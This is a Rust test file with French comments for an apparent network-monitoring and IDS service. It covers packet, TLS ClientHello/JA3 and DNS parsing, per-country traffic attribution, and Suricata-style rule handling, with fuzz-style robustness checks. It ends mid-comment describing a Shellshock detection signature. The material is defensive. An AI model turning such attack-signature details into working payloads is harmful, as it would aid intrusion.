//! Tests des fonctions pures qui lisent des données venues du réseau ou de fichiers externes.
//! Le service est compilé avec panic = "abort" : un index hors limites tuerait le service SYSTEM. D'où, en
//! plus des cas valides, un « mini-fuzz » : toutes les troncatures d'un message valide et des milliers
//! d'entrées pseudo-aléatoires, qui ne doivent jamais provoquer de panique.
//!   cargo test --release

use std::net::Ipv4Addr;

/// Générateur pseudo-aléatoire déterministe (xorshift), pour des tests reproductibles
struct Hasard(u64);

impl Hasard {
    fn suivant(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }

    fn octets(&mut self, max: usize) -> Vec<u8> {
        let n = (self.suivant() % max as u64) as usize;
        (0..n).map(|_| self.suivant() as u8).collect()
    }
}

/// Toutes les troncatures, puis des variantes corrompues octet par octet
fn torturer(valide: &[u8], f: &mut dyn FnMut(&[u8])) {
    for n in 0..=valide.len() {
        f(&valide[..n]);
    }
    let mut h = Hasard(0x9E37_79B9_7F4A_7C15);
    for _ in 0..3000 {
        let mut v = valide.to_vec();
        for _ in 0..4 {
            if !v.is_empty() {
                let i = (h.suivant() % v.len() as u64) as usize;
                v[i] = h.suivant() as u8;
            }
        }
        f(&v);
        f(&h.octets(600));
    }
}

// ------------------------------------------------------------ paquets IP

fn paquet_udp(charge: &[u8]) -> Vec<u8> {
    let total = 20 + 8 + charge.len();
    let mut p = vec![0x45, 0, (total >> 8) as u8, total as u8, 0, 0, 0x40, 0, 64, 17, 0, 0, 10, 0, 0, 2, 198, 51, 100, 1];
    p.extend_from_slice(&[0xC3, 0x50, 0, 9, 0, (8 + charge.len()) as u8, 0, 0]);
    p.extend_from_slice(charge);
    p
}

#[test]
fn decoder_paquet_udp() {
    let d = paquet_udp(b"bonjour");
    let p = crate::capture::decoder_test(&d, Ipv4Addr::new(10, 0, 0, 2)).expect("paquet valide");
    assert!(!p.entrant);
    assert_eq!(p.proto, 17);
    assert_eq!(p.port_destination, 9);
    assert_eq!(p.destination, Ipv4Addr::new(198, 51, 100, 1));
    assert_eq!(p.charge, b"bonjour");
}

#[test]
fn decoder_sans_panique() {
    let valide = paquet_udp(b"0123456789abcdef");
    torturer(&valide, &mut |d| {
        let _ = crate::capture::decoder_test(d, Ipv4Addr::new(10, 0, 0, 2));
    });
}

/// T-4 : trafic sans programme nommé, raison publiée dans trafic.json (`NonAttribue`). Mêmes noms qu'avant (« System »,
/// nom, « PID n », « ? ») ; chaque « ? » et chaque « PID n » a sa raison, un programme nommé n'en a aucune
#[test]
fn t4_trafic_non_attribue_raison() {
    use crate::capture::{attribuer, NonAttribue, NonAttribue::*, TCP, UDP};
    assert_eq!(attribuer(TCP, 50_000, Some(4), None), ("System".to_string(), None));
    assert_eq!(attribuer(TCP, 50_000, Some(1234), Some("msedge")), ("msedge".to_string(), None));
    assert_eq!(attribuer(UDP, 50_000, Some(1234), None), ("PID 1234".to_string(), Some(ProcessusTermine)));
    assert_eq!(attribuer(1, 0, None, None), ("?".to_string(), Some(HorsTcpUdp)), "ICMP");
    assert_eq!(attribuer(50, 0, None, None), ("?".to_string(), Some(HorsTcpUdp)), "IPsec ESP");
    assert_eq!(attribuer(TCP, 0, None, None), ("?".to_string(), Some(SansPort)), "fragment qui n'est pas le premier");
    assert_eq!(attribuer(UDP, 0, None, None).1, Some(SansPort));
    assert_eq!(attribuer(TCP, 443, None, None), ("?".to_string(), Some(SansProprietaire)));
    assert_eq!(attribuer(UDP, 53_000, None, Some("ignoré")).1, Some(SansProprietaire), "sans PID, un nom ne compte pas");
    // Codes stables, et ordre des cases des compteurs
    let codes: Vec<&str> = NonAttribue::TOUTES.iter().map(|r| r.code()).collect();
    assert_eq!(codes, ["HorsTcpUdp", "SansPort", "SansProprietaire", "ProcessusTermine"]);
    for (i, r) in NonAttribue::TOUTES.iter().enumerate() {
        assert_eq!(*r as usize, i, "{r:?}");
    }
    // Compteurs et lignes publiées : raisons sans octet omises, la plus grosse d'abord, sommes saturées
    use crate::trafic::{lignes_non_attribuees, noter_non_attribue, LigneNonAttribue};
    let ligne = |r: &str, e: u64, s: u64| LigneNonAttribue { raison: r.into(), entrant: e, sortant: s };
    let mut c = [(0u64, 0u64); 4];
    assert!(lignes_non_attribuees(&c).is_empty(), "rien de non attribué : liste vide");
    noter_non_attribue(&mut c, SansProprietaire, true, 98);
    noter_non_attribue(&mut c, SansProprietaire, false, 2);
    noter_non_attribue(&mut c, HorsTcpUdp, true, 6);
    noter_non_attribue(&mut c, ProcessusTermine, false, 11);
    let l = lignes_non_attribuees(&c);
    assert_eq!(l, vec![ligne("SansProprietaire", 98, 2), ligne("ProcessusTermine", 0, 11), ligne("HorsTcpUdp", 6, 0)]);
    assert_eq!(serde_json::to_string(&l[0]).unwrap(), r#"{"Raison":"SansProprietaire","Entrant":98,"Sortant":2}"#);
    noter_non_attribue(&mut c, SansPort, true, u64::MAX);
    noter_non_attribue(&mut c, SansPort, true, 5);
    assert_eq!(lignes_non_attribuees(&c)[0], ligne("SansPort", u64::MAX, 0), "compteur saturé, jamais repassé à zéro");
    // Câblage : même périmètre que la ligne « ? » (trafic public seulement), publié, remis à zéro à minuit
    let t = include_str!("trafic.rs").replace("\r\n", "\n");
    let p = &t[t.find("fn paquet(&mut self").unwrap()..];
    let prive = p.find("if privee(ip)").unwrap();
    let attribution = p.find("let (programme, raison) = contexte.attribution(p);").expect("raison relevée avec le nom");
    assert!(prive < attribution, "trafic privé exclu comme pour les programmes");
    assert!(t.contains("non_attribue: lignes_non_attribuees(&self.non_attribue),"), "publié dans trafic.json");
    assert!(t.contains("self.applications.clear();") && t.contains("self.non_attribue = [(0, 0); 4];"), "remis à zéro avec le reste");
    assert!(include_str!("capture.rs").replace("\r\n", "\n").contains("    pub fn programme(&self, p: &Paquet) -> String {\n        self.attribution(p).0\n    }"), "DPI et IDS : même nom qu'avant");
}

/// T-19 (étape 1, service) : carte du trafic. Par pays : programmes avec leurs volumes et destinations principales,
/// bornés et triés ; seuls les pays qui ont du trafic, détail pour les plus gros seulement
#[test]
fn t19_trafic_pays_programmes_destinations_bornes() {
    use crate::trafic::{lignes_pays, VueDestination, MAX_DESTINATIONS_PAYS, MAX_PAYS, MAX_PAYS_DETAILLES, MAX_PROGRAMMES_PAYS};
    use std::time::Duration;
    let v = |ip: [u8; 4], nom: &'static str, pays: &'static str, programme: &'static str, e: u64, s: u64| VueDestination {
        ip: Ipv4Addr::from(ip), nom, pays, programme, entrant: e, sortant: s, recent: (0, 0), active: false,
    };
    let vues = vec![
        v([198, 51, 100, 1], "a.example.com", "US", "msedge.exe", 100, 10),
        v([198, 51, 100, 2], "", "US", "msedge.exe", 50, 5),
        v([198, 51, 100, 3], "b.example.net", "US", "Teams.exe", 300, 0),
        v([203, 0, 113, 2], "c.example.org", "DE", "?", 7, 1),
        v([192, 0, 2, 3], "sans-pays.example", "", "msedge.exe", 999, 999),
    ];
    let l = lignes_pays(&vues, Duration::from_secs(10));
    assert_eq!(l.iter().map(|p| p.code.as_str()).collect::<Vec<_>>(), ["US", "DE"], "pays sans code omis, le plus gros d'abord");
    let us = &l[0];
    assert_eq!((us.entrant, us.sortant, us.destinations), (450, 15, 3), "champs existants inchangés");
    let pv: Vec<(&str, u64, u64)> = us.programmes_volumes.iter().map(|p| (p.nom.as_str(), p.entrant, p.sortant)).collect();
    assert_eq!(pv, [("Teams.exe", 300, 0), ("msedge.exe", 150, 15)], "volumes par programme additionnés, le plus gros d'abord");
    let dp: Vec<(String, &str, &str, u64)> = us.destinations_principales.iter().map(|d| (d.ip.clone(), d.nom.as_str(), d.programme.as_str(), d.entrant + d.sortant)).collect();
    assert_eq!(dp, [("198.51.100.3".to_string(), "b.example.net", "Teams.exe", 300), ("198.51.100.1".to_string(), "a.example.com", "msedge.exe", 110),
        ("198.51.100.2".to_string(), "", "msedge.exe", 55)], "adresse et nom de même nature que Destinations");
    assert_eq!(l[1].programmes_volumes[0].nom, "?", "programme désigné comme dans les listes existantes");
    assert_eq!(serde_json::to_string(&us.programmes_volumes[0]).unwrap(), r#"{"Nom":"Teams.exe","Entrant":300,"Sortant":0}"#);
    assert_eq!(serde_json::to_string(&us.destinations_principales[2]).unwrap(),
        r#"{"Ip":"198.51.100.2","Nom":"","Programme":"msedge.exe","Entrant":50,"Sortant":5}"#);

    // Bornes : programmes et destinations par pays, nombre de pays détaillés, nombre de pays
    let noms: Vec<String> = (0..40).map(|i| format!("p{i}.exe")).collect();
    let codes: Vec<String> = (0..300).map(|i| format!("{}{}", (b'A' + (i / 26) as u8) as char, (b'A' + (i % 26) as u8) as char)).collect();
    let mut grosses = Vec::new();
    for (i, c) in codes.iter().enumerate() {
        let n = if i == 0 { 40 } else { 1 };
        for j in 0..n {
            grosses.push(VueDestination { ip: Ipv4Addr::from(((i as u32) << 8) | j as u32), nom: "", pays: c.as_str(), programme: noms[j].as_str(),
                entrant: 10_000 - i as u64 + j as u64, sortant: 0, recent: (0, 0), active: false });
        }
    }
    let l = lignes_pays(&grosses, Duration::from_secs(10));
    assert_eq!(l.len(), MAX_PAYS, "nombre de pays borné");
    assert_eq!(l[0].code, "AA");
    assert_eq!(l[0].destinations, 40, "le compte des destinations n'est pas borné, seule la liste l'est");
    assert_eq!(l[0].programmes_volumes.len(), MAX_PROGRAMMES_PAYS);
    assert_eq!(l[0].programmes_volumes[0].nom, "p39.exe");
    assert_eq!(l[0].destinations_principales.len(), MAX_DESTINATIONS_PAYS);
    assert!(l[0].programmes.len() <= 8, "liste existante, toujours bornée à 8");
    assert!(l.iter().take(MAX_PAYS_DETAILLES).all(|p| !p.destinations_principales.is_empty()));
    assert!(l.iter().skip(MAX_PAYS_DETAILLES).all(|p| p.destinations_principales.is_empty() && p.programmes_volumes.is_empty()),
        "détail réservé aux pays les plus gros");
    assert!(serde_json::to_string(&l).unwrap().len() < 200_000, "trafic.json reste petit");
    // Volumes saturés, jamais de dépassement
    let max = [v([192, 0, 2, 9], "", "FR", "x", u64::MAX, u64::MAX), v([192, 0, 2, 8], "", "FR", "x", u64::MAX, 1)];
    let l = lignes_pays(&max, Duration::from_secs(10));
    assert_eq!((l[0].entrant, l[0].sortant), (u64::MAX, u64::MAX));
    assert_eq!(l[0].programmes_volumes[0].entrant, u64::MAX);
}

/// T-19 : débit récent par pays (épaisseur des arcs) : octets des dix dernières secondes environ, relevés aux deux
/// écritures précédentes de trafic.json ; aucune collecte nouvelle
#[test]
fn t19_trafic_debit_recent() {
    use crate::trafic::{debit_recent, decaler_cliches, lignes_pays, VueDestination};
    use std::time::Duration;
    assert_eq!(debit_recent(10_000, Duration::from_secs(10)), 1_000);
    assert_eq!(debit_recent(10_000, Duration::from_millis(5_000)), 2_000);
    assert_eq!(debit_recent(10_000, Duration::ZERO), 10_000, "durée nulle : une seconde au moins, jamais de division par zéro");
    assert_eq!(debit_recent(u64::MAX, Duration::from_secs(1)), u64::MAX);
    // Instantanés : deux écritures en arrière ; une destination nouvelle compte tout ce qu'elle a échangé
    let mut c = [(0u64, 0u64); 2];
    assert_eq!(decaler_cliches(&mut c, (100, 10)), (100, 10));
    assert_eq!(decaler_cliches(&mut c, (150, 10)), (150, 10), "fenêtre de deux écritures");
    assert_eq!(decaler_cliches(&mut c, (160, 30)), (60, 20));
    assert_eq!(decaler_cliches(&mut c, (160, 30)), (10, 20));
    assert_eq!(decaler_cliches(&mut c, (160, 30)), (0, 0), "rien de récent : débit nul");
    assert_eq!(decaler_cliches(&mut c, (5, 5)), (0, 0), "compteur plus petit (jour nouveau) : jamais négatif");
    // Somme par pays
    let d = |pays: &'static str, recent: (u64, u64)| VueDestination { ip: Ipv4Addr::new(192, 0, 2, 4), nom: "", pays, programme: "a", entrant: 1, sortant: 1, recent, active: true };
    let l = lignes_pays(&[d("US", (8_000, 2_000)), d("US", (2_000, 0)), d("JP", (0, 50))], Duration::from_secs(10));
    assert_eq!((l[0].code.as_str(), l[0].debit_entrant_recent, l[0].debit_sortant_recent), ("US", 1_000, 200));
    assert_eq!((l[1].code.as_str(), l[1].debit_entrant_recent, l[1].debit_sortant_recent), ("JP", 0, 5));
    assert!(l[0].active);
    // Câblage : instantanés relevés à chaque écriture, fenêtre mesurée, remis à zéro avec les destinations
    let t = include_str!("trafic.rs").replace("\r\n", "\n");
    let e = &t[t.find("    fn ecrire(&mut self) {").unwrap()..];
    assert!(e.contains("decaler_cliches(&mut d.cliches, (d.entrant, d.sortant))"), "instantanés relevés à l'écriture");
    assert!(e.contains("let pays = lignes_pays(&vues, duree_recente);"), "lignes des pays par la décision pure");
    assert!(t.contains("self.destinations.clear();"), "jour nouveau : destinations et instantanés repartent de zéro");
}

/// T-19 : pays des connexions signalées (même seuil que l'onglet « Suspectes » de Connexions : score au seuil d'alerte
/// ou menace connue), publiés par trafic.json, bornés ; adresses relevées par le moniteur, aucune collecte nouvelle
#[test]
fn t19_pays_des_connexions_signalees() {
    use crate::commun::FluxInfo;
    use crate::moniteur::{ips_signalees, MAX_IPS_SIGNALEES};
    use crate::trafic::{pays_signales, MAX_PAYS_SIGNALES};
    let f = |ip: &str, score: i32, raisons: &str| FluxInfo { ip: ip.into(), score, raisons: raisons.into(), ..Default::default() };
    let flux = vec![
        f("192.0.2.5", crate::commun::SEUIL_ALERTE, "NON SIGNÉ"),
        f("192.0.2.6", crate::commun::SEUIL_ALERTE - 1, "IP DIRECTE"),
        f("192.0.2.7", 0, "MENACE CONNUE (liste)"),
        f("192.0.2.5", 9, "doublon"),
        f("2001:db8::1", 9, "IPv6 : hors de la carte (IPv4 seulement)"),
        f("pas une adresse", 9, ""),
    ];
    assert_eq!(ips_signalees(&flux), [Ipv4Addr::new(192, 0, 2, 5), Ipv4Addr::new(192, 0, 2, 7)]);
    let beaucoup: Vec<FluxInfo> = (0..768u32).map(|i| f(&Ipv4Addr::from([0xC000_0200u32, 0xC633_6400, 0xCB00_7100][(i / 256) as usize] + i % 256).to_string(), 5, "")).collect();
    assert_eq!(ips_signalees(&beaucoup).len(), MAX_IPS_SIGNALEES, "borné");

    let pays = |ip: Ipv4Addr| match ip.octets()[3] { 1 | 2 => Some("RU".to_string()), 10 => Some("CN".to_string()), 20 => Some(String::new()), _ => None };
    let ips = [Ipv4Addr::new(192, 0, 2, 10), Ipv4Addr::new(192, 0, 2, 1), Ipv4Addr::new(192, 0, 2, 2), Ipv4Addr::new(192, 0, 2, 20), Ipv4Addr::new(192, 0, 2, 30)];
    assert_eq!(pays_signales(&ips, pays), ["CN", "RU"], "triés, sans doublon, sans pays inconnu");
    let tous: Vec<Ipv4Addr> = (0..1_000u32).map(Ipv4Addr::from).collect();
    assert_eq!(pays_signales(&tous, |ip| Some(format!("{:03}", u32::from(ip)))).len(), MAX_PAYS_SIGNALES, "borné");
    // Câblage : le moniteur publie les adresses à chaque relevé, trafic.json les traduit en pays
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("*self.partage.ips_signalees.lock().unwrap() = ips_signalees(&flux);"), "relevé du moniteur partagé");
    let t = include_str!("trafic.rs").replace("\r\n", "\n");
    assert!(t.contains("pays_signales: pays_signales(&signalees, |ip| geo.pays(ip)),"), "publié dans trafic.json");
}

/// T-19 : trafic.json écrit avant T-19 relu sans erreur (champs nouveaux vides), et noms des champs publiés
#[test]
fn t19_trafic_ancien_format_relu() {
    use crate::trafic::{Etat, LignePays};
    let ancien = r#"{"Code":"US","Entrant":5,"Sortant":6,"Destinations":2,"Programmes":["a"],"Active":true}"#;
    let p: LignePays = serde_json::from_str(ancien).expect("ancienne ligne de pays relue");
    assert_eq!((p.code.as_str(), p.entrant, p.programmes.len()), ("US", 5, 1));
    assert!(p.programmes_volumes.is_empty() && p.destinations_principales.is_empty());
    assert_eq!((p.debit_entrant_recent, p.debit_sortant_recent), (0, 0));
    let e: Etat = serde_json::from_str(r#"{"MisAJour":"x","Pays":[{"Code":"FR"}],"Serie":[],"NonAttribue":[]}"#).expect("ancien fichier relu");
    let j = serde_json::to_string(&e).unwrap();
    assert!(j.contains(r#""PaysSignales":[]"#), "{j}");
    let j = serde_json::to_string(&p).unwrap();
    for champ in ["\"ProgrammesVolumes\":[]", "\"DestinationsPrincipales\":[]", "\"DebitEntrantRecent\":0", "\"DebitSortantRecent\":0"] {
        assert!(j.contains(champ), "{champ} dans {j}");
    }
}

// ------------------------------------------------------------ TLS ClientHello

/// ClientHello minimal : TLS 1.2, deux suites (dont une GREASE), SNI, groupes, formats de points
fn client_hello(nom: &str) -> Vec<u8> {
    let mut ext = Vec::new();
    // SNI (0)
    let mut sni = vec![0, 0];
    let liste_len = 3 + nom.len();
    sni.extend_from_slice(&((liste_len + 2) as u16).to_be_bytes());
    sni.extend_from_slice(&(liste_len as u16).to_be_bytes());
    sni.push(0);
    sni.extend_from_slice(&(nom.len() as u16).to_be_bytes());
    sni.extend_from_slice(nom.as_bytes());
    ext.extend(sni);
    // GREASE (0x0a0a), ignoré par JA3
    ext.extend_from_slice(&[0x0a, 0x0a, 0, 0]);
    // supported_groups (10) : 29, 23
    ext.extend_from_slice(&[0, 10, 0, 6, 0, 4, 0, 29, 0, 23]);
    // ec_point_formats (11) : 0
    ext.extend_from_slice(&[0, 11, 0, 2, 1, 0]);
    let mut corps = vec![0x03, 0x03];
    corps.extend_from_slice(&[0u8; 32]);
    corps.push(0);
    corps.extend_from_slice(&[0, 4, 0x13, 0x01, 0x2a, 0x2a]);
    corps.extend_from_slice(&[1, 0]);
    corps.extend_from_slice(&(ext.len() as u16).to_be_bytes());
    corps.extend(ext);
    let mut hs = vec![1, 0, (corps.len() >> 8) as u8, corps.len() as u8];
    hs.extend(corps);
    let mut rec = vec![0x16, 0x03, 0x01, (hs.len() >> 8) as u8, hs.len() as u8];
    rec.extend(hs);
    rec
}

#[test]
fn client_hello_sni_et_ja3() {
    use md5::{Digest, Md5};
    let (sni, ja3) = crate::dpi::client_hello_test(&client_hello("www.example.com")).expect("ClientHello valide");
    assert_eq!(sni.as_deref(), Some("www.example.com"));
    // GREASE exclu des suites et des extensions
    let attendu: String = Md5::digest(b"771,4865,0-10-11,29-23,0").iter().map(|o| format!("{o:02x}")).collect();
    assert_eq!(ja3, attendu);
}

#[test]
fn client_hello_sans_panique() {
    torturer(&client_hello("exemple.lu"), &mut |d| {
        let _ = crate::dpi::client_hello_test(d);
    });
}

// ------------------------------------------------------------ DNS, LLMNR, NBNS

fn question_dns(nom: &str) -> Vec<u8> {
    let mut q = vec![0x12, 0x34, 0x01, 0, 0, 1, 0, 0, 0, 0, 0, 0];
    for partie in nom.split('.') {
        q.push(partie.len() as u8);
        q.extend_from_slice(partie.as_bytes());
    }
    q.extend_from_slice(&[0, 0, 1, 0, 1]);
    q
}

#[test]
fn noms_dns() {
    assert_eq!(crate::dpi::nom_question_test(&question_dns("Mairie.Example.LU")).as_deref(), Some("mairie.example.lu"));
    torturer(&question_dns("a.b.c.example.lu"), &mut |d| {
        let _ = crate::dpi::nom_question_test(d);
        let _ = crate::ndr::nom_dns_test(d);
        let _ = crate::ndr::nom_nbns_test(d);
    });
}

// ------------------------------------------------------------ règles IDS

#[test]
fn regles_integrees_lisibles() {
    let (regles, ignorees) = crate::ids::lire_texte_test(crate::ids::REGLES_INTEGREES);
    assert_eq!(ignorees, 0, "toutes les règles intégrées doivent être prises en charge");
    assert!(regles >= 15);
}

#[test]
fn regle_contenu_hexa_et_correspondance() {
    let r = r#"alert udp any any -> any any (msg:"test"; content:"ab|43 44|"; nocase; content:!"zz"; sid:1;)"#;
    assert!(crate::ids::correspond_test(r, b"xx AbCD yy").expect("règle lisible"));
    assert!(!crate::ids::correspond_test(r, b"xx AbCD zz").expect("règle lisible"), "contenu nié présent");
    let r = r#"alert tcp any any -> any any (msg:"d"; content:"GET"; depth:3; content:"admin"; distance:0; within:20; sid:2;)"#;
    assert!(crate::ids::correspond_test(r, b"GET /admin HTTP/1.1").unwrap());
    assert!(!crate::ids::correspond_test(r, b"POST /admin").unwrap(), "depth : GET doit être au début");
}

#[test]
fn regles_non_prises_en_charge_ignorees() {
    let (n, ignorees) = crate::ids::lire_texte_test("alert tcp any any -> any any (msg:\"x\"; pcre:\"/a+/\"; sid:3;)\nalert foo\n# commentaire\n");
    assert_eq!((n, ignorees), (0, 2));
}

/// Second audit, B-4-02 : une variable inconnue dans l'en-tête ne vaut plus « toutes les adresses » ni « tous les
/// ports » ; la règle est ignorée et comptée, comme une option non prise en charge. Les variables connues gardent leur
/// sens ($HOME_NET, $EXTERNAL_NET, $HTTP_PORTS…)
#[test]
fn ids_variable_inconnue_ignoree() {
    use crate::ids::lire_texte_test;
    // Négatifs : variables inconnues, seules, niées ou dans une liste, côté adresses et côté ports
    for regle in [
        r#"alert tcp $FOO_NET any -> any any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any any -> !$FOO_NET any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp [$HOME_NET,$FOO_NET] any -> any any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any any -> any $FOO_PORTS (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any [80,$FOO_PORTS] -> any any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any any -> any !$FOO_PORTS (msg:"x"; content:"abc"; sid:1;)"#,
    ] {
        assert_eq!(lire_texte_test(regle), (0, 1), "variable inconnue : règle ignorée et comptée : {regle}");
    }
    // Positifs : variables connues, inchangées
    for regle in [
        r#"alert tcp $HOME_NET any -> $EXTERNAL_NET any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp !$HOME_NET any -> [$HOME_NET,192.0.2.0/24] any (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any any -> any $HTTP_PORTS (msg:"x"; content:"abc"; sid:1;)"#,
        r#"alert tcp any [$SSH_PORTS,$ORACLE_PORTS] -> any !$FILE_DATA_PORTS (msg:"x"; content:"abc"; sid:1;)"#,
    ] {
        assert_eq!(lire_texte_test(regle), (1, 0), "variable connue : règle prise en charge : {regle}");
    }
}

/// Second audit, B-4-02 (décision du coordinateur) : les variables standard du suricata.yaml par défaut (version 7)
/// prennent leur valeur par défaut au lieu de rendre la règle ignorée ; une variable inventée reste ignorée
#[test]
fn ids_variables_standard_de_suricata() {
    use crate::capture::Paquet;
    use crate::ids::{correspond_paquet_test, lire_texte_test};
    let paquet = |source: [u8; 4], destination: [u8; 4], port_destination: u16| Paquet {
        entrant: true, proto: 6, source: source.into(), destination: destination.into(), port_source: 50000,
        port_destination, longueur: 43, drapeaux: 0x18, charge: b"abc",
    };
    // $HTTP_SERVERS vaut $HOME_NET : chargée, s'applique au réseau local seulement
    let r = r#"alert tcp $EXTERNAL_NET any -> $HTTP_SERVERS any (msg:"x"; content:"abc"; sid:1;)"#;
    assert_eq!(lire_texte_test(r), (1, 0));
    assert_eq!(correspond_paquet_test(r, &paquet([203, 0, 113, 5], [192, 168, 0, 10], 80)), Some(true), "serveur du réseau local");
    assert_eq!(correspond_paquet_test(r, &paquet([203, 0, 113, 5], [198, 51, 100, 7], 80)), Some(false), "adresse publique : pas un $HOME_NET");
    // $AIM_SERVERS vaut $EXTERNAL_NET
    let r = r#"alert tcp $HOME_NET any -> $AIM_SERVERS any (msg:"x"; content:"abc"; sid:2;)"#;
    assert_eq!(correspond_paquet_test(r, &paquet([192, 168, 0, 10], [198, 51, 100, 7], 5190)), Some(true));
    assert_eq!(correspond_paquet_test(r, &paquet([192, 168, 0, 10], [10, 0, 0, 7], 5190)), Some(false));
    // Ports : $MODBUS_PORTS 502, $SHELLCODE_PORTS tous sauf 80 (et nié : 80 seulement)
    let r = r#"alert tcp any any -> any $MODBUS_PORTS (msg:"x"; content:"abc"; sid:3;)"#;
    assert_eq!(correspond_paquet_test(r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], 502)), Some(true));
    assert_eq!(correspond_paquet_test(r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], 503)), Some(false));
    let r = r#"alert tcp any any -> any $SHELLCODE_PORTS (msg:"x"; content:"abc"; sid:4;)"#;
    assert_eq!(correspond_paquet_test(r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], 4444)), Some(true));
    assert_eq!(correspond_paquet_test(r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], 80)), Some(false));
    let r = r#"alert tcp any any -> any !$SHELLCODE_PORTS (msg:"x"; content:"abc"; sid:5;)"#;
    assert_eq!(correspond_paquet_test(r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], 80)), Some(true));
    // Toutes les variables standard chargées
    for v in ["$SMTP_SERVERS", "$SQL_SERVERS", "$DNS_SERVERS", "$TELNET_SERVERS", "$DC_SERVERS", "$DNP3_SERVER", "$DNP3_CLIENT",
              "$MODBUS_SERVER", "$MODBUS_CLIENT", "$ENIP_SERVER", "$ENIP_CLIENT"] {
        assert_eq!(lire_texte_test(&format!(r#"alert tcp any any -> {v} any (msg:"x"; content:"abc"; sid:6;)"#)), (1, 0), "{v}");
    }
    for v in ["$DNP3_PORTS", "$FTP_PORTS", "[$FTP_PORTS,$MODBUS_PORTS]", "$GENEVE_PORTS", "$VXLAN_PORTS", "$TEREDO_PORTS"] {
        assert_eq!(lire_texte_test(&format!(r#"alert tcp any any -> any {v} (msg:"x"; content:"abc"; sid:7;)"#)), (1, 0), "{v}");
    }
    // Valeurs de GENEVE (6081), VXLAN (4789) et Teredo (3544)
    for (v, port) in [("$GENEVE_PORTS", 6081u16), ("$VXLAN_PORTS", 4789), ("$TEREDO_PORTS", 3544)] {
        let r = format!(r#"alert tcp any any -> any {v} (msg:"x"; content:"abc"; sid:11;)"#);
        assert_eq!(correspond_paquet_test(&r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], port)), Some(true), "{v}");
        assert_eq!(correspond_paquet_test(&r, &paquet([10, 0, 0, 1], [10, 0, 0, 2], port + 1)), Some(false), "{v}");
    }
    // Négatifs : variable inventée ; $SHELLCODE_PORTS dans une liste (négation partielle, non représentable) ; $GTP_PORTS,
    // absent du suricata.yaml de la version 7
    for regle in [
        r#"alert tcp any any -> $INVENTE_SERVERS any (msg:"x"; content:"abc"; sid:8;)"#,
        r#"alert tcp any any -> any [21,$SHELLCODE_PORTS] (msg:"x"; content:"abc"; sid:9;)"#,
        r#"alert udp any any -> any $GTP_PORTS (msg:"x"; content:"abc"; sid:10;)"#,
    ] {
        assert_eq!(lire_texte_test(regle), (0, 1), "{regle}");
    }
}

/// Second audit, B-4-01 : une règle dont tous les `content` sont niés n'a pas de motif pour la recherche en une passe ;
/// elle passait par le seul en-tête, sans que ses contenus niés soient évalués. Chemin réel du moteur (`touchees`) : la
/// règle ne se déclenche que si aucun contenu nié n'est présent
#[test]
fn ids_regle_sans_contenu_positif_evalue_ses_negations() {
    use crate::capture::Paquet;
    use crate::ids::sids_declenches_test;
    let paquet = |charge: &'static [u8]| Paquet {
        entrant: true, proto: 6, source: [203, 0, 113, 5].into(), destination: [192, 168, 0, 10].into(), port_source: 50000,
        port_destination: 80, longueur: 40 + charge.len(), drapeaux: 0x18, charge,
    };
    let regle = r#"alert tcp any any -> any any (content:!"abc"; sid:1;)"#;
    assert_eq!(sids_declenches_test(regle, &paquet(b"xx abc yy")), Vec::<u64>::new(), "contenu nié présent : pas de déclenchement");
    assert_eq!(sids_declenches_test(regle, &paquet(b"xx abd yy")), vec![1], "contenu nié absent : déclenchement");
    // Options du contenu nié évaluées aussi (depth) ; deux négations : aucune des deux ne doit être présente
    let regle = r#"alert tcp any any -> any any (content:!"GET"; depth:3; sid:2;)"#;
    assert_eq!(sids_declenches_test(regle, &paquet(b"GET /")), Vec::<u64>::new());
    assert_eq!(sids_declenches_test(regle, &paquet(b"POST /GET")), vec![2], "GET hors des 3 premiers octets");
    let regle = r#"alert tcp any any -> any any (content:!"abc"; content:!"def"; sid:3;)"#;
    assert_eq!(sids_declenches_test(regle, &paquet(b"..def..")), Vec::<u64>::new());
    assert_eq!(sids_declenches_test(regle, &paquet(b"..xyz..")), vec![3]);
    // Règle sans aucun contenu (flags:S seul) : inchangée, l'en-tête suffit
    let syn = Paquet { drapeaux: 0x02, charge: b"", longueur: 40, ..paquet(b"") };
    assert_eq!(sids_declenches_test(r#"alert tcp any any -> any 80 (flags:S; sid:4;)"#, &syn), vec![4]);
    // Relecture de #273 : comme Suricata, une règle à contenu (nié ou non) ne correspond jamais à un paquet sans charge
    // utile (SYN, ACK) ; avec l'IPS, une règle drop bloquerait sinon un simple ACK
    let ack = Paquet { drapeaux: 0x10, charge: b"", longueur: 40, ..paquet(b"") };
    for regle in [r#"alert tcp any any -> any any (content:!"abc"; sid:1;)"#, r#"drop tcp any any -> any any (content:!"abc"; content:!"def"; sid:3;)"#] {
        assert_eq!(sids_declenches_test(regle, &ack), Vec::<u64>::new(), "ACK sans charge : {regle}");
        assert_eq!(sids_declenches_test(regle, &syn), Vec::<u64>::new(), "SYN sans charge : {regle}");
    }
    assert_eq!(crate::ids::correspond_test(r#"alert tcp any any -> any any (content:!"abc"; sid:1;)"#, b""), Some(false), "charge vide");
}

#[test]
fn regles_sans_panique() {
    let base = br#"alert tcp $EXTERNAL_NET any -> $HOME_NET [80,8080:8090] (msg:"x"; content:"|41 42|"; offset:2; depth:5; dsize:>3; flags:S; sid:7;)"#;
    torturer(base, &mut |d| {
        let _ = crate::ids::lire_texte_test(&String::from_utf8_lossy(d));
    });
}

/// IDS, règle Shellshock (sid 9000011, rév. 2), correction de bruit hors phase 3 : constaté, une alerte CRITIQUE sur
/// un téléchargement chiffré de plusieurs gigaoctets (réponses d'un port 443) ; « () { » puis « }; » n'importe où
